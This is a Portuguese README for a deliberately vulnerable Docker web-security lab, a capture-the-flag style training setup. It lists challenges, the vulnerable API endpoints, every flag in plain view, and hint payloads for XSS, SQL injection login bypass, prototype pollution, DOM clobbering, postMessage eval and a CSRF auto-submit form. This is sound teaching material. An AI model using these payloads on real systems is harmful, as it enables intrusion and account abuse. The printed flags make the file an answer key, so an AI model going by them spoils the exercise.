# VulnLab - Laboratorio de Seguranca Web

Um ambiente Docker completo para aprender sobre vulnerabilidades de seguranca em aplicacoes web, com foco em JavaScript frontend.

## Arquitetura

```
┌─────────────────────────────────────────────────────────┐
│                    NGINX (porta 8080)                    │
│                    Reverse Proxy                         │
├─────────────────────────────────────────────────────────┤
│     FRONTEND (HTML/CSS/JS)    │    BACKEND (Node.js)    │
│     Paginas Vulneraveis       │    API Vulneravel       │
├─────────────────────────────────────────────────────────┤
│                      MySQL 8.0                           │
│                    Banco de Dados                        │
└─────────────────────────────────────────────────────────┘
```

## Inicio Rapido

```bash
# Clonar/navegar ate o diretorio
cd vuln-lab

# Subir todos os containers
docker-compose up --build

# Acessar no navegador
http://localhost:8080
```

## Desafios Disponiveis

### Nivel Facil (100 pontos cada)

| Desafio | Descricao | Flag |
|---------|-----------|------|
| XSS Stored | Injete scripts no mural de comentarios | `FLAG{xss_st0r3d_1s_d4ng3r0us}` |
| postMessage | Explore comunicacao sem validacao de origem | `FLAG{p0stm3ss4g3_0r1g1n_byp4ss}` |
| CSRF | Forje requisicoes de usuarios autenticados | `FLAG{csrf_f0rg3ry_succ3ss}` |
| Directory Listing | Encontre arquivos expostos no servidor | `FLAG{d1r3ct0ry_l1st1ng_3xp0s3d}` |

### Nivel Medio (150-200 pontos)

| Desafio | Descricao | Flag |
|---------|-----------|------|
| SQL Injection | Extraia dados via injecao SQL | `FLAG{sql_1nj3ct10n_m4st3r}` |
| Prototype Pollution | Manipule Object.prototype para escalar privilegios | `FLAG{pr0t0typ3_p0llut10n_pwn3d}` |
| DOM Clobbering | Sobrescreva variaveis globais via HTML | `FLAG{d0m_cl0bb3r1ng_m4st3r}` |
| IDOR | Acesse dados de outros usuarios | `FLAG{1d0r_4cc3ss_c0ntr0l_f41l}` |
| Broken Auth | Bypass de autenticacao | `FLAG{br0k3n_4uth_byp4ss3d}` |

### Boss Final (500 pontos)

| Desafio | Descricao | Flag |
|---------|-----------|------|
| Master | Encontre todas as flags secretas | `FLAG{y0u_f0und_4ll_th3_s3cr3ts}` |

## Endpoints da API

### Publicos
- `GET /api/health` - Health check
- `GET /api/comments` - Lista comentarios
- `POST /api/comments` - Adiciona comentario
- `GET /api/search?q=` - Busca produtos (SQL Injection)
- `GET /api/config` - Configuracao exposta

### Autenticacao
- `POST /api/login` - Login (SQL Injection)
- `GET /api/users/:id` - Dados do usuario (IDOR)

### Vulneraveis
- `POST /api/settings` - Atualiza configuracoes (Prototype Pollution)
- `GET /api/redirect?url=` - Redirecionamento (Open Redirect)
- `GET /api/fetch-url?url=` - Fetch de URL (SSRF)
- `GET /api/admin/flags` - Flags admin (requer prototype pollution)

## Dicas por Desafio

### 1. XSS Stored
```html
<script>alert('XSS')</script>
<img src=x onerror="alert(document.cookie)">
<svg onload="fetch('/api/admin/flags').then(r=>r.json()).then(alert)">
```

### 2. SQL Injection
```sql
-- Busca
' UNION SELECT 1,username,password,4,5 FROM users--

-- Login
admin' --
```

### 3. Prototype Pollution
```json
{"__proto__": {"isAdmin": true}}
```

### 4. DOM Clobbering
```html
<form id="config"><input name="isAdmin" value="1"></form>
```

### 5. postMessage
```javascript
// De uma pagina externa
targetWindow.postMessage({type: 'getUserData'}, '*');
targetWindow.postMessage({type: 'eval', code: 'alert(1)'}, '*');
```

### 6. CSRF
```html
<form action="http://localhost:8080/api/transfer" method="POST" id="f">
    <input name="to" value="attacker">
    <input name="amount" value="1000">
</form>
<script>document.getElementById('f').submit()</script>
```

### 7. Directory Listing
```
http://localhost:8080/files/
```

### 8. IDOR
```
GET /api/users/1
GET /api/users/2
GET /api/users/5  (flag_keeper)
```

## Estrutura do Projeto

```
vuln-lab/
├── docker-compose.yml      # Orquestracao dos containers
├── README.md               # Este arquivo
├── backend/
│   ├── Dockerfile
│   ├── package.json
│   └── server.js           # API vulneravel
├── frontend/
│   ├── Dockerfile
│   ├── index.html          # Pagina principal
│   ├── css/
│   │   └── style.css
│   ├── js/
│   │   └── main.js
│   └── challenges/         # Paginas dos desafios
│       ├── xss.html
│       ├── prototype.html
│       ├── dom-clobbering.html
│       ├── postmessage.html
│       ├── sqli.html
│       └── csrf.html
├── nginx/
│   ├── Dockerfile
│   └── nginx.conf          # Configuracao do proxy
└── database/
    └── init.sql            # Schema e dados iniciais
```

## Comandos Uteis

```bash
# Subir ambiente
docker-compose up -d

# Ver logs
docker-compose logs -f

# Logs de um servico especifico
docker-compose logs -f backend

# Reiniciar um servico
docker-compose restart backend

# Derrubar tudo
docker-compose down

# Derrubar e limpar volumes (reset do banco)
docker-compose down -v

# Rebuild apos mudancas
docker-compose up --build
```

## Ferramentas Recomendadas

- **Burp Suite** - Interceptar e modificar requisicoes
- **OWASP ZAP** - Scanner de vulnerabilidades
- **Browser DevTools** - Console, Network, Application
- **curl/httpie** - Requisicoes via terminal
- **sqlmap** - Automatizacao de SQL Injection

## Avisos

- Este ambiente e APENAS para fins educacionais
- NAO use estas tecnicas em sistemas sem autorizacao
- Execute apenas em ambiente local/isolado
- As vulnerabilidades sao INTENCIONAIS

## Recursos de Estudo

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [HackTheBox](https://www.hackthebox.eu/)
- [TryHackMe](https://tryhackme.com/)

---

Bom hacking! 🎯
